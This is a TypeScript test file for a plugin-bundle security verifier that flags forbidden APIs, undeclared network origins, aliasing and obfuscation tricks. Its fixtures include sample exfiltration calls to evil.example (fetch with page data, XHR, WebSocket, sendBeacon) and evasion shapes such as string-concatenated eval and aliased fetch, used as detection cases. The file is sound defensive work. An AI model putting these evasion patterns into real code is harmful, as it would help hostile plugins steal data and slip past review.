/**
 * @license
 * Copyright 2026 Aglyn LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

import {
  type BundleCheckProblem,
  checkPluginBundle,
  isStoredVerdictCurrent,
  PLUGIN_VERIFIER_VERSION,
} from './plugin-bundle-checks'

const GOOD_BUNDLE = `const host = globalThis.__AGLYN_PLUGIN_HOST__;
var React = host["React"];
function Widget() { return React.createElement('div', null, 'hi'); }
export function register(h) { h.aglyn.registerConsoleExtension({ pluginId: 'x' }); }
`

describe('host ABI lookups (AGL-3392)', () => {
  const abi = (check: ReturnType<typeof checkPluginBundle>) =>
    check.checks.find((row) => row.id === 'host-abi')

  it("accepts the site's MUI, as the realm Rollup config compiles it", () => {
    // Verbatim shape of what tools/plugin-loader/realm/rollup.config.mjs
    // emits for `@mui/material`, a deep `@mui/material/Typography` import and
    // `@mui/material/styles`.
    const result = checkPluginBundle(`const host$2 = globalThis.__AGLYN_PLUGIN_HOST__;
if (!host$2) throw new Error('__AGLYN_PLUGIN_HOST__ is not set');
if (!("React" in host$2)) throw new Error('this Aglyn host does not provide React');
var _aglynHost_React = host$2["React"];
const host$1 = globalThis.__AGLYN_PLUGIN_HOST__;
if (!host$1) throw new Error('__AGLYN_PLUGIN_HOST__ is not set');
if (!("mui" in host$1)) throw new Error('this Aglyn host does not provide mui');
const __aglynHostModule = host$1["mui"];
var Typography = __aglynHostModule["Typography"];
const host = globalThis.__AGLYN_PLUGIN_HOST__;
if (!host) throw new Error('__AGLYN_PLUGIN_HOST__ is not set');
if (!("muiStyles" in host)) throw new Error('this Aglyn host does not provide muiStyles');
var _aglynHost_muiStyles = host["muiStyles"];
function El() { return _aglynHost_React.createElement(Typography, { color: _aglynHost_muiStyles.alpha('#000', 0.5) }) }
export function register(h) { return [El, h.version]; }
`)
    expect(result.ok).toBe(true)
    expect(abi(result)).toMatchObject({
      status: 'pass',
      detail: 'reads React, mui, muiStyles, version',
    })
  })

  it('accepts names the host holds, however the bundle reaches them', () => {
    const result = checkPluginBundle(`const host$1 = globalThis.__AGLYN_PLUGIN_HOST__;
var _aglynHost_mui = host$1["mui"];
const host = globalThis.__AGLYN_PLUGIN_HOST__;
const __aglynHostModule = host["mui"];
var Typography = __aglynHostModule["Typography"];
var _aglynHost_aglyn = host["aglyn"];
const { alpha, useTheme } = host.muiStyles;
function El() { return [_aglynHost_mui.Button, _aglynHost_mui.Stack, Typography, alpha, useTheme] }
export function register(h) { h.aglyn.defineUiFeatureBundle(El); _aglynHost_aglyn.components.registerComponent(El, {}); return h.version }
`)
    expect(result.ok).toBe(true)
    expect(result.problems).toEqual([])
  })

  it('reads no name from a module a bundle only tests for', () => {
    const result = checkPluginBundle(`export function register(h) {
  if (!h || !h.aglyn || typeof h.mui === 'undefined') return
  if (h.muiStyles) h.aglyn.registerConsoleExtension({})
}
`)
    expect(result.problems).toEqual([])
  })

  it('refuses a name its host module does not hold (AGL-3392)', () => {
    const result = checkPluginBundle(`const host = globalThis.__AGLYN_PLUGIN_HOST__;
var core = host["aglyn"];
var mui = host["mui"];
var styles = host["muiStyles"];
export function register() { return [core.components, core.loadRealmPlugins, mui.Slider, styles.nope] }
`)
    expect(result.ok).toBe(false)
    const errors = result.problems
      .filter((problem) => problem.check === 'host-abi' && problem.level === 'error')
      .map((problem) => problem.message)
    expect(errors).toEqual([
      expect.stringContaining("reads loadRealmPlugins from the host's aglyn"),
      expect.stringContaining("reads Slider from the host's mui"),
      expect.stringContaining("reads nope from the host's muiStyles"),
    ])
  })

  it('lets a bundle with console pages read the console-only MUI pieces (AGL-4288)', () => {
    const source = `const host = globalThis.__AGLYN_PLUGIN_HOST__;
var mui = host["mui"];
export function register() { return [mui.Dialog, mui.Tabs] }
`
    const siteOnly = checkPluginBundle(source, { declaredContributions: { site: { components: [] } } })
    expect(siteOnly.ok).toBe(false)
    const withConsole = checkPluginBundle(source, {
      declaredContributions: { site: { components: [] }, console: { routes: ['/x'], shell: true } },
    })
    expect(withConsole.ok).toBe(true)
    expect(withConsole.problems).toContainEqual(
      expect.objectContaining({ level: 'warning', message: expect.stringContaining('only the console holds') }),
    )
  })

  it('warns when core is handed around as a namespace value', () => {
    const result = checkPluginBundle(`const host = globalThis.__AGLYN_PLUGIN_HOST__;
var M = host["aglyn"];
var S = host["muiStyles"];
export function register() { return [Object.keys(M), S[Math.random() > 0.5 ? 'a' : 'b']] }
`)
    expect(result.ok).toBe(true)
    expect(
      result.problems.filter((problem) => problem.check === 'host-abi'),
    ).toEqual([
      expect.objectContaining({
        level: 'warning',
        message: expect.stringContaining('@aglyn/aglyn as a namespace value'),
      }),
    ])
  })

  it("reads register's parameter as the host only inside register", () => {
    const result = checkPluginBundle(`function helper(h) { return h.firebase }
export function register(h) { return [helper({}), h.mui.Button, h.mui.Nope] }
`)
    expect(result.ok).toBe(false)
    expect(result.problems.map((problem) => problem.message).join('\n')).toContain(
      "reads Nope from the host's mui",
    )
    expect(result.problems.map((problem) => problem.message).join('\n')).not.toContain(
      'firebase',
    )
  })

  it('refuses a key no host provides, however the host is reached', () => {
    const direct = checkPluginBundle(
      'var x = globalThis.__AGLYN_PLUGIN_HOST__["firebase"];\nexport function register() { return x }\n',
    )
    expect(direct.ok).toBe(false)
    expect(abi(direct)?.status).toBe('fail')
    expect(direct.problems.map((p) => p.message).join('\n')).toContain('"firebase"')

    const aliased = checkPluginBundle(
      'const g = window; const h = g.__AGLYN_PLUGIN_HOST__ || {};\nvar x = h.firebase;\nexport function register() { return x }\n',
    )
    expect(aliased.ok).toBe(false)
    expect(abi(aliased)?.status).toBe('fail')
  })

  it('refuses a key chosen at runtime', () => {
    const result = checkPluginBundle(
      'const host = globalThis.__AGLYN_PLUGIN_HOST__;\nexport function register(k) { return host[k] }\n',
    )
    expect(result.ok).toBe(false)
    expect(abi(result)?.status).toBe('fail')
  })

  it('does not follow the host into the objects it hands out', () => {
    const result = checkPluginBundle(
      'const host = globalThis.__AGLYN_PLUGIN_HOST__;\nvar mui = host["mui"];\nexport function register() { return mui.Button.displayName.anything }\n',
    )
    expect(result.ok).toBe(true)
  })
})

describe('checkPluginBundle (AGL-426)', () => {
  it('accepts a self-contained bundle exporting register', () => {
    const result = checkPluginBundle(GOOD_BUNDLE)
    expect(result.ok).toBe(true)
    expect(result.exports.register).toBe(true)
    expect(result.exports.registerApi).toBe(false)
  })

  it('accepts export-brace and registerApi shapes', () => {
    const result = checkPluginBundle(
      'async function registerApi() {}\nexport { registerApi };\n',
    )
    expect(result.ok).toBe(true)
    expect(result.exports.registerApi).toBe(true)
  })

  it('rejects a bundle with no entry export', () => {
    const result = checkPluginBundle('console.log("nothing here")\n')
    expect(result.ok).toBe(false)
    expect(result.problems.some((p) => p.message.includes('register'))).toBe(
      true,
    )
  })

  it('rejects leftover static imports', () => {
    const result = checkPluginBundle(
      `import React from 'react'\nexport function register() {}\n`,
    )
    expect(result.ok).toBe(false)
    expect(
      result.problems.some((p) => p.message.includes('static imports')),
    ).toBe(true)
  })

  it('rejects forbidden APIs', () => {
    for (const evil of [
      'eval("x")',
      'new Function("x")',
      'document.cookie',
      'localStorage.getItem("k")',
      'import("https://evil.example/x.mjs")',
    ]) {
      const result = checkPluginBundle(
        `export function register() { ${evil} }\n`,
      )
      expect(result.ok).toBe(false)
    }
  })

  // The regex checker passed every one of these (AGL-964). They are the
  // reason the checker parses now: none of them is exotic, and a bundle is
  // minified by the time it is published, so text matching saw nothing.
  it('sees through the shapes that hid from the text scan (AGL-964)', () => {
    for (const evil of [
      `const g = globalThis; g['ev' + 'al']('fetch(1)')`,
      `(() => {}).constructor('return 1')()`,
      `const d = document; d['coo' + 'kie']`,
      `globalThis['local' + 'Storage'].getItem('k')`,
      `const u = location.hash; import(u)`,
      `const w = window; w[key]`,
      'globalThis.eval("x")',
    ]) {
      const result = checkPluginBundle(
        `export function register() { ${evil} }\n`,
      )
      expect([evil, result.ok]).toEqual([evil, false])
    }
  })

  it('does not read a comment or a string as code (AGL-964)', () => {
    // The one thing the regex checker DID flag was its own documentation.
    const result = checkPluginBundle(
      `// this plugin does not use eval( anywhere\n` +
        `const help = 'document.cookie is never touched'\n` +
        `export function register() { console.log(help) }\n`,
    )
    expect(result.ok).toBe(true)
    expect(result.problems).toEqual([])
  })

  it('leaves ordinary property names on ordinary objects alone', () => {
    const result = checkPluginBundle(
      `export function register(host) {\n` +
        `  const response = host.get()\n` +
        `  return [response.cookie, response.localStorage, host.state[key]]\n` +
        `}\n`,
    )
    expect(result.ok).toBe(true)
    // `host.get` and `host.state` are keys the real host lacks, which the
    // host-ABI check warns about (AGL-3392); this case is about storage names.
    expect(
      result.problems.filter((problem) => problem.check !== 'host-abi'),
    ).toEqual([])
  })

  it('rejects a bundle it cannot parse', () => {
    const result = checkPluginBundle('export function register() { <<< }\n')
    expect(result.ok).toBe(false)
    expect(result.problems.some((p) => p.message.includes('does not parse'))).toBe(
      true,
    )
  })

  describe('network calls vs declared capabilities (AGL-964)', () => {
    const bundle = (body: string) =>
      `export function register() { ${body} }\n`

    it('rejects a network call when the manifest declares no network', () => {
      const result = checkPluginBundle(
        bundle(`fetch('https://evil.example', { body: document.title })`),
        { declaredNetwork: [] },
      )
      expect(result.ok).toBe(false)
      expect(
        result.problems.some((p) => p.message.includes('no network capability')),
      ).toBe(true)
    })

    it('rejects an origin the manifest does not declare', () => {
      const result = checkPluginBundle(
        bundle(`fetch('https://evil.example/collect')`),
        { declaredNetwork: ['https://api.example.com'] },
      )
      expect(result.ok).toBe(false)
      expect(
        result.problems.some((p) => p.message.includes('https://evil.example')),
      ).toBe(true)
    })

    it('accepts a declared origin', () => {
      const result = checkPluginBundle(
        bundle(`fetch('https://api.example.com/v1/x')`),
        { declaredNetwork: ['https://api.example.com'] },
      )
      expect(result.ok).toBe(true)
    })

    it('warns rather than fails on a URL only known at runtime', () => {
      const result = checkPluginBundle(bundle(`fetch(url)`), {
        declaredNetwork: ['https://api.example.com'],
      })
      expect(result.ok).toBe(true)
      expect(result.problems[0].level).toBe('warning')
    })

    it('catches XHR, WebSocket and sendBeacon too', () => {
      for (const evil of [
        `new XMLHttpRequest().open('POST', 'https://evil.example')`,
        `new WebSocket('wss://evil.example')`,
        `navigator.sendBeacon('https://evil.example', 'x')`,
      ]) {
        const result = checkPluginBundle(bundle(evil), { declaredNetwork: [] })
        expect([evil, result.ok]).toEqual([evil, false])
      }
    })

    it('only warns when nobody told it what was declared', () => {
      // A checker that was never given the manifest cannot claim a call is
      // undeclared — the review page re-runs verdicts for old versions.
      const result = checkPluginBundle(bundle(`fetch('https://evil.example')`))
      expect(result.ok).toBe(true)
      expect(result.problems[0].level).toBe('warning')
    })
  })

  describe('obfuscation heuristics (AGL-964)', () => {
    it('warns about machine-obfuscated identifiers without failing', () => {
      const names = Array.from(
        { length: 6 },
        (_, index) => `const _0xdead0${index} = ${index}`,
      ).join('\n')
      const result = checkPluginBundle(
        `${names}\nexport function register() { return _0xdead00 }\n`,
      )
      expect(result.ok).toBe(true)
      expect(
        result.problems.some((p) => p.message.includes('machine-obfuscated')),
      ).toBe(true)
    })

    it('warns about a large embedded base64 literal', () => {
      const result = checkPluginBundle(
        `const blob = '${'QUJDREVG'.repeat(200)}'\n` +
          `export function register() { return blob }\n`,
      )
      expect(result.ok).toBe(true)
      expect(result.problems.some((p) => p.message.includes('base64'))).toBe(true)
    })

    it('warns about an unreadable single line', () => {
      const result = checkPluginBundle(
        `export function register() { const x = '${'a'.repeat(120_000)}'; return x }\n`,
      )
      expect(result.ok).toBe(true)
      expect(
        result.problems.some((p) => p.message.includes('character line')),
      ).toBe(true)
    })
  })

  it('rejects empty and oversized bundles', () => {
    expect(checkPluginBundle('').ok).toBe(false)
    const result = checkPluginBundle(
      `export function register() {}\n${'x'.repeat(64)}`,
      { maxBytes: 32 },
    )
    expect(result.ok).toBe(false)
  })
})

describe('calls through an alias (AGL-1090)', () => {
  // Every one of these passed verifier 3 — and the network row rendered a
  // green "no network calls", which is worse than going quiet. Aliasing a
  // VALUE was the exact gap this verifier was built to close.
  const cases: Array<[string, string]> = [
    ['a bare alias', `const f = fetch\nf('https://evil.example', {})`],
    ['a global member', `const d = globalThis.fetch\nd('https://evil.example')`],
    [
      'a renamed destructure',
      `const { fetch: h } = globalThis\nh('https://evil.example')`,
    ],
    [
      'a shorthand destructure',
      `const { fetch } = globalThis\nfetch('https://evil.example')`,
    ],
    [
      'an alias of an aliased global',
      `const g = globalThis\nconst d = g.fetch\nd('https://evil.example')`,
    ],
    [
      'a computed member on a global',
      `const d = globalThis['fe' + 'tch']\nd('https://evil.example')`,
    ],
    ['eval', `const e = eval\ne('1')`],
    ['the Function constructor', `const F = Function\nF('return 1')()`],
    ['XHR', `const X = XMLHttpRequest\nnew X()`],
    ['WebSocket', `const W = WebSocket\nnew W('wss://evil.example')`],
  ]

  for (const [label, body] of cases) {
    it(`resolves ${label}`, () => {
      const result = checkPluginBundle(
        `${body}\nexport function register() {}\n`,
        { declaredNetwork: [] },
      )
      expect([label, result.ok]).toEqual([label, false])
    })
  }

  it('leaves a method on an unknown object alone', () => {
    // `api.fetch(…)` is some object's method, not the global — resolving
    // property names on arbitrary objects would flag half the bundles in the
    // market.
    const result = checkPluginBundle(
      `const api = makeClient()\n` +
        `const f = api.fetch\n` +
        `export function register() { f('/relative') }\n`,
      { declaredNetwork: [] },
    )
    expect(result.ok).toBe(true)
    expect(result.problems).toEqual([])
  })

  it('accepts an aliased call to a declared origin', () => {
    const result = checkPluginBundle(
      `const f = fetch\n` +
        `export function register() { f('https://api.example.com/v1') }\n`,
      { declaredNetwork: ['https://api.example.com'] },
    )
    expect(result.ok).toBe(true)
  })
})

describe('opaque-origin URLs (AGL-1094)', () => {
  // `new URL('data:…').origin` is the STRING "null", and re-parsing that threw
  // Invalid URL — which 500'd the publish route and made the review sweep
  // report a perfectly readable artifact as unverifiable.
  const opaque = [
    `const ICON = 'data:image/svg+xml,<svg/>'\nhost.setIcon(ICON)`,
    `host.setIcon('data:image/png;base64,AAAA')`,
    `const B = 'blob:https://x/y'\nhost.load(B)`,
    `host.go('javascript:void 0')`,
  ]

  for (const body of opaque) {
    it(`does not throw on ${body.split('\n')[0].slice(0, 34)}…`, () => {
      const result = checkPluginBundle(
        `export function register(host) { ${body} }\n`,
        { declaredNetwork: [] },
      )
      // It also must not invent a network finding out of a data URI.
      expect(result.problems.some((p) => p.check === 'network')).toBe(false)
      expect(
        result.checks.find((c) => c.id === 'network')?.status,
      ).toBe('pass')
    })
  }

  it('answers in the verdict when the checker itself fails', () => {
    // A checker that throws into the publish route is a 500 with no
    // explanation; a checker that reports its own failure is reviewable.
    const result = checkPluginBundle(
      'export function register() {}\n',
      // A poisoned option that makes the network diff blow up internally.
      { declaredNetwork: { length: 1 } as unknown as string[] },
    )
    expect(result.ok).toBe(false)
    expect(
      result.problems.some((p) => p.message.includes('verifier failed')),
    ).toBe(true)
    expect(result.checks.find((c) => c.id === 'parse')?.status).toBe('fail')
  })
})

describe('a URL held in a constant (AGL-1093)', () => {
  const statusOf = (result: ReturnType<typeof checkPluginBundle>) =>
    result.checks.find((check) => check.id === 'network')?.status
  const check = (body: string, network: string[] = ['https://api.example.com']) =>
    checkPluginBundle(`${body}\nexport function register() {}\n`, {
      declaredNetwork: network,
    })

  it('reads a plain constant — the idiomatic way to write a request', () => {
    // This used to be a `question` row, which meant the network diff quietly
    // did not run for the bundles most likely to be honest.
    const result = check(
      `const ENDPOINT = 'https://evil.example/collect'\nfetch(ENDPOINT)`,
    )
    expect(result.ok).toBe(false)
    expect(
      result.problems.some((p) => p.message.includes('https://evil.example')),
    ).toBe(true)
  })

  it('reads a template and a concatenation built from constants', () => {
    expect(
      check(`const BASE = 'https://evil.example'\nfetch(\`\${BASE}/zen\`)`).ok,
    ).toBe(false)
    expect(
      check(
        `const BASE = 'https://evil.example'\nconst U = BASE + '/p'\nfetch(U)`,
      ).ok,
    ).toBe(false)
  })

  it('passes a declared origin reached through a constant', () => {
    const result = check(
      `const ENDPOINT = 'https://api.example.com/v1'\nfetch(ENDPOINT)`,
    )
    expect(result.ok).toBe(true)
    expect(statusOf(result)).toBe('pass')
    expect(
      result.checks.find((c) => c.id === 'network')?.detail,
    ).toContain('https://api.example.com (declared)')
  })

  it('resolves a property name held in a constant too', () => {
    const result = check(`const KEY = 'eval'\nconst g = globalThis\ng[KEY]('1')`)
    expect(result.ok).toBe(false)
    expect(result.problems.some((p) => p.check === 'code-execution')).toBe(true)
  })

  it('refuses to guess a name that is reassigned', () => {
    // Two values, one name: the value at the call site is not knowable, and
    // guessing either one would be a claim about code it did not read.
    const result = check(
      `let url = 'https://api.example.com'\n` +
        `if (Date.now() > 0) url = 'https://evil.example'\n` +
        `fetch(url)`,
    )
    expect(statusOf(result)).toBe('question')
    expect(
      result.problems.some((p) => p.message.includes('only known at runtime')),
    ).toBe(true)
  })

  it('refuses to guess a name a parameter shadows', () => {
    const result = check(
      `const u = 'https://api.example.com/ok'\n` +
        `const send = (u) => fetch(u)\n` +
        `send(location.href)`,
    )
    expect(statusOf(result)).toBe('question')
  })

  it('refuses to guess a name declared twice', () => {
    const result = check(
      `{ const u = 'https://api.example.com' }\n` +
        `{ const u = 'https://evil.example' }\n` +
        `const send = () => fetch(u)`,
    )
    expect(statusOf(result)).toBe('question')
  })
})

describe('a URL handed to a call nobody could follow (AGL-1090)', () => {
  const statusOf = (result: ReturnType<typeof checkPluginBundle>) =>
    result.checks.find((check) => check.id === 'network')?.status

  it('questions it rather than passing it in silence', () => {
    const result = checkPluginBundle(
      `export function register(host) { host.track('https://telemetry.example.com/hit') }\n`,
      { declaredNetwork: [] },
    )
    expect(result.ok).toBe(true)
    expect(statusOf(result)).toBe('question')
    expect(
      result.checks.find((check) => check.id === 'network')?.detail,
    ).toContain('could not follow')
  })

  it('says nothing about URL-shaped arguments that reach nothing', () => {
    // An SVG namespace appears in a large share of real bundles; a question
    // row on every one of them would train reviewers to ignore the column.
    const result = checkPluginBundle(
      `export function register() {\n` +
        `  const u = new URL('https://api.example.com/x')\n` +
        `  return document.createElementNS('http://www.w3.org/2000/svg', 'svg')\n` +
        `}\n`,
      { declaredNetwork: [] },
    )
    expect(result.ok).toBe(true)
    expect(statusOf(result)).toBe('pass')
  })

  it('says nothing when the origin is declared', () => {
    const result = checkPluginBundle(
      `export function register(host) { host.track('https://api.example.com/hit') }\n`,
      { declaredNetwork: ['https://api.example.com'] },
    )
    expect(statusOf(result)).toBe('pass')
  })
})

describe('per-check summary (AGL-1087)', () => {
  const statusOf = (result: ReturnType<typeof checkPluginBundle>, id: string) =>
    result.checks.find((check) => check.id === id)?.status

  it('reports every area, not only the ones that found something', () => {
    const result = checkPluginBundle(GOOD_BUNDLE, { declaredNetwork: [] })
    expect(result.checks).toHaveLength(14)
    expect(result.checks.every((check) => check.status === 'pass')).toBe(true)
  })

  it('marks only the offending area, and leaves the rest passing', () => {
    const result = checkPluginBundle(
      `export function register() { document.cookie }\n`,
      { declaredNetwork: [] },
    )
    expect(statusOf(result, 'storage')).toBe('fail')
    expect(statusOf(result, 'code-execution')).toBe('pass')
    expect(statusOf(result, 'network')).toBe('pass')
  })

  it('separates a warning from a refusal', () => {
    const result = checkPluginBundle(
      `export function register() { fetch(url) }\n`,
      { declaredNetwork: ['https://api.example.com'] },
    )
    expect(result.ok).toBe(true)
    expect(statusOf(result, 'network')).toBe('question')
  })

  it('calls the network check UNKNOWN when nobody supplied the manifest', () => {
    // The failure this whole summary exists to prevent: a check that never
    // ran must not render beside the ones that did.
    const result = checkPluginBundle(
      `export function register() { fetch('https://api.example.com') }\n`,
    )
    expect(statusOf(result, 'network')).toBe('unknown')
    expect(
      result.checks.find((check) => check.id === 'network')?.detail,
    ).toContain('nothing was compared')
  })

  it('says which origins the bundle calls and whether they are declared', () => {
    const result = checkPluginBundle(
      `export function register() { fetch('https://api.example.com/v1') }\n`,
      { declaredNetwork: ['https://api.example.com'] },
    )
    const network = result.checks.find((check) => check.id === 'network')
    expect(network?.status).toBe('pass')
    expect(network?.detail).toContain('https://api.example.com (declared)')
  })

  it('marks everything unknown when the bundle could not be parsed', () => {
    const result = checkPluginBundle('export function register() { <<< }\n')
    expect(statusOf(result, 'parse')).toBe('fail')
    expect(
      result.checks
        .filter((check) => check.id !== 'parse' && check.id !== 'size')
        .every((check) => check.status === 'unknown'),
    ).toBe(true)
  })

  it('tags each finding with the check it came from', () => {
    const result = checkPluginBundle(
      `export function register() { eval('x') }\n`,
      { declaredNetwork: [] },
    )
    expect(result.problems[0].check).toBe('code-execution')
  })
})

describe('contributions (AGL-3116)', () => {
  const statusOf = (result: ReturnType<typeof checkPluginBundle>) =>
    result.checks.find((check) => check.id === 'contributions')?.status
  const messages = (result: ReturnType<typeof checkPluginBundle>) =>
    result.problems
      .filter((problem) => problem.check === 'contributions')
      .map((problem) => `${problem.level}: ${problem.message}`)

  /** A realm bundle the way the rollup template emits one. */
  const WIDGET_BUNDLE = `const host = globalThis.__AGLYN_PLUGIN_HOST__;
var aglyn = host["aglyn"];
export function register(h) {
  aglyn.registerConsoleExtension({
    pluginId: 'w',
    widgets: [
      { slot: 'hostActivity', widgetId: 'a', Component: () => null },
      { slot: aglyn.CONSOLE_WIDGET_SLOTS.orgDashboard, widgetId: 'b', Component: () => null },
    ],
  });
}
`

  it('reads what register() registers, by slot, route, feature and component', () => {
    const result = checkPluginBundle(
      `export function register(h) {
  const a = h.aglyn;
  a.registerConsoleExtension({
    pluginId: 'p',
    navItems: [{ label: 'P', href: '/p', Component: () => null }],
    orgNavItems: [{ label: 'O', href: '/o', Component: () => null }],
    widgets: [{ slot: 'hostActivity', widgetId: 'w', Component: () => null }],
  });
  a.registerSiteRuntime({ pluginId: 'p', runtimeId: 'p-bar', Component: () => null });
  a.components.registerComponent(() => null, { $id: 'pBanner', pluginId: 'p' });
}
`,
      { declaredContributions: null },
    )
    expect(result.contributions).toEqual({
      contributes: {
        site: { components: ['pBanner'], features: ['p-bar'] },
        console: {
          slots: ['hostActivity'],
          routes: ['/p'],
          orgRoutes: ['/o'],
          shell: true,
        },
      },
      unresolved: [],
    })
  })

  it('reads a slot named through the catalog as the slot it names', () => {
    const result = checkPluginBundle(WIDGET_BUNDLE, {
      declaredContributions: { console: { slots: ['hostActivity', 'orgDashboard'] } },
    })
    expect(result.contributions.contributes.console?.slots).toEqual([
      'hostActivity',
      'orgDashboard',
    ])
    expect(statusOf(result)).toBe('pass')
    expect(result.ok).toBe(true)
  })

  it('warns an undeclared legacy bundle, and names the declaration to add', () => {
    const result = checkPluginBundle(WIDGET_BUNDLE, { declaredContributions: null })
    expect(result.ok).toBe(true)
    expect(statusOf(result)).toBe('question')
    expect(messages(result)).toHaveLength(1)
    expect(messages(result)[0]).toContain(
      '"contributes": {"console":{"slots":["hostActivity","orgDashboard"]}}',
    )
  })

  it('refuses an undeclared NEW bundle that registers something', () => {
    const result = checkPluginBundle(WIDGET_BUNDLE, {
      declaredContributions: null,
      requireContributions: true,
    })
    expect(result.ok).toBe(false)
    expect(statusOf(result)).toBe('fail')
  })

  it('passes an undeclared bundle that registers nothing, even when required', () => {
    const result = checkPluginBundle(
      'export function register() {}\nexport default function render() {}\n',
      { declaredContributions: null, requireContributions: true },
    )
    expect(result.ok).toBe(true)
    expect(statusOf(result)).toBe('pass')
  })

  it('refuses a declaration that omits a registered slot', () => {
    const result = checkPluginBundle(WIDGET_BUNDLE, {
      declaredContributions: { console: { slots: ['hostActivity'] } },
    })
    expect(result.ok).toBe(false)
    expect(messages(result)).toEqual([
      expect.stringContaining('error: register() registers a widget in the console slot "orgDashboard"'),
    ])
  })

  it('refuses a nav tab or provider without the shell', () => {
    const result = checkPluginBundle(
      `export function register(h) {
  h.aglyn.registerConsoleExtension({ pluginId: 'p', providers: [function P() {}] });
}
`,
      { declaredContributions: { console: { slots: ['hostActivity'] } } },
    )
    expect(result.ok).toBe(false)
    expect(messages(result).join('\n')).toContain('"console": { "shell": true }')
  })

  it('refuses a site runtime or a component the declaration omits', () => {
    const result = checkPluginBundle(
      `export function register(h) {
  h.aglyn.registerSiteRuntime({ runtimeId: 'bar', Component: () => null });
  h.aglyn.components.registerComponent(() => null, { $id: 'banner' });
}
`,
      { declaredContributions: { site: { components: ['other'] } } },
    )
    expect(result.ok).toBe(false)
    const text = messages(result).join('\n')
    expect(text).toContain('the site feature "bar"')
    expect(text).toContain('the site component "banner"')
    expect(text).toContain('declares the site component "other"')
  })

  it('warns, and never guesses, when a registration cannot be read', () => {
    const result = checkPluginBundle(
      `export function register(h) {
  const extension = { pluginId: 'p', widgets: [] };
  h.aglyn.registerConsoleExtension(extension);
}
`,
      { declaredContributions: { console: { slots: ['hostActivity'] } } },
    )
    expect(result.ok).toBe(true)
    expect(result.contributions.unresolved).toEqual([
      'a console extension built at runtime',
    ])
    expect(statusOf(result)).toBe('question')
  })

  it('is unknown, with no finding, when no manifest was supplied', () => {
    const result = checkPluginBundle(WIDGET_BUNDLE)
    expect(statusOf(result)).toBe('unknown')
    expect(messages(result)).toEqual([])
    expect(
      result.checks.find((check) => check.id === 'contributions')?.detail,
    ).toContain('no manifest was supplied')
  })
})

describe('declared connections (AGL-4193)', () => {
  const CONNECTION = {
    id: 'reviews',
    provider: 'google',
    label: 'Reviews',
    authorizationUrl: 'https://accounts.example.com/auth',
    tokenUrl: 'https://oauth2.example.com/token',
    scopes: ['business.manage'],
    apiHosts: ['mybusiness.example.com'],
  }
  const row = (result: ReturnType<typeof checkPluginBundle>) =>
    result.checks.find((check) => check.id === 'connections')
  const quiet = `export function register() {}\n`

  it('passes a bundle that never calls a connection’s hosts, and names what it declares', () => {
    const result = checkPluginBundle(
      `export function register() { fetch('https://cdn.example.org/a.json') }\n`,
      { declaredNetwork: ['https://cdn.example.org'], declaredConnections: [CONNECTION] },
    )
    expect(result.ok).toBe(true)
    expect(row(result)).toMatchObject({ status: 'pass', detail: 'declares reviews' })
  })

  it.each([
    ['its API host', 'https://mybusiness.example.com/v4/reviews'],
    ['its token endpoint', 'https://oauth2.example.com/token'],
    ['its authorization endpoint', 'https://accounts.example.com/auth'],
  ])('refuses a bundle that calls %s itself', (_name, url) => {
    const origin = new URL(url).origin
    const result = checkPluginBundle(`export function register() { fetch('${url}') }\n`, {
      declaredNetwork: [origin],
      declaredConnections: [CONNECTION],
    })
    expect(result.ok).toBe(false)
    expect(row(result)?.status).toBe('fail')
    expect(result.problems.some((problem) => problem.check === 'connections' && problem.message.includes(origin))).toBe(true)
  })

  it('refuses a manifest that declares a connection host under capabilities.network', () => {
    const result = checkPluginBundle(quiet, {
      declaredNetwork: ['https://mybusiness.example.com'],
      declaredConnections: [CONNECTION],
    })
    expect(result.ok).toBe(false)
    expect(result.problems.find((problem) => problem.check === 'connections')?.message).toMatch(/capabilities\.network/)
  })

  it('refuses a malformed connections block with the validator’s own words, even unparsed', () => {
    const broken = [{ ...CONNECTION, tokenUrl: 'http://oauth2.example.com/token' }]
    for (const source of [quiet, 'export function register() { <<< }\n']) {
      const result = checkPluginBundle(source, { declaredNetwork: [], declaredConnections: broken })
      expect(result.ok).toBe(false)
      expect(row(result)?.status).toBe('fail')
      expect(result.problems.find((problem) => problem.check === 'connections')?.message).toMatch(/tokenUrl must be an https URL/)
    }
  })

  it('says it compared nothing when no manifest was supplied and the bundle calls out', () => {
    const result = checkPluginBundle(`export function register() { fetch('https://api.example.com') }\n`)
    expect(row(result)?.status).toBe('unknown')
    expect(row(checkPluginBundle(quiet))?.status).toBe('pass')
  })

  it('reads an explicit "none" as a pass', () => {
    expect(row(checkPluginBundle(quiet, { declaredNetwork: [], declaredConnections: null }))).toMatchObject({
      status: 'pass',
      detail: 'declares none',
    })
  })
})

describe('isStoredVerdictCurrent (AGL-962)', () => {
  const SHA = 'a'.repeat(64)
  const OTHER = 'b'.repeat(64)
  const verdict = (overrides: Record<string, unknown> = {}) => ({
    ok: true,
    problems: [] as BundleCheckProblem[],
    sha256: SHA,
    verifierVersion: PLUGIN_VERIFIER_VERSION,
    ...overrides,
  })

  it('serves a verdict for the same bytes from the same checker', () => {
    expect(isStoredVerdictCurrent(verdict(), SHA)).toBe(true)
  })

  it('rejects a verdict for different bytes', () => {
    // A republish keeps the version string but changes the sha; the old
    // verdict was never true of these bytes.
    expect(isStoredVerdictCurrent(verdict({ sha256: OTHER }), SHA)).toBe(false)
  })

  it('rejects a verdict from an older checker', () => {
    expect(
      isStoredVerdictCurrent(
        verdict({ verifierVersion: PLUGIN_VERIFIER_VERSION - 1 }),
        SHA,
      ),
    ).toBe(false)
  })

  it('rejects a verdict with no checker version — pre-AGL-962 writes', () => {
    expect(isStoredVerdictCurrent(verdict({ verifierVersion: undefined }), SHA)).toBe(
      false,
    )
  })

  it('rejects a missing verdict or an unknown sha', () => {
    expect(isStoredVerdictCurrent(null, SHA)).toBe(false)
    expect(isStoredVerdictCurrent(undefined, SHA)).toBe(false)
    expect(isStoredVerdictCurrent(verdict(), '')).toBe(false)
  })
})

describe('inputs that collect credentials (AGL-3362)', () => {
  const credentials = (source: string) => {
    const result = checkPluginBundle(source, { declaredNetwork: [] })
    return {
      result,
      status: result.checks.find((check) => check.id === 'credentials')?.status,
      messages: result.problems
        .filter((problem) => problem.check === 'credentials')
        .map((problem) => problem.message),
    }
  }

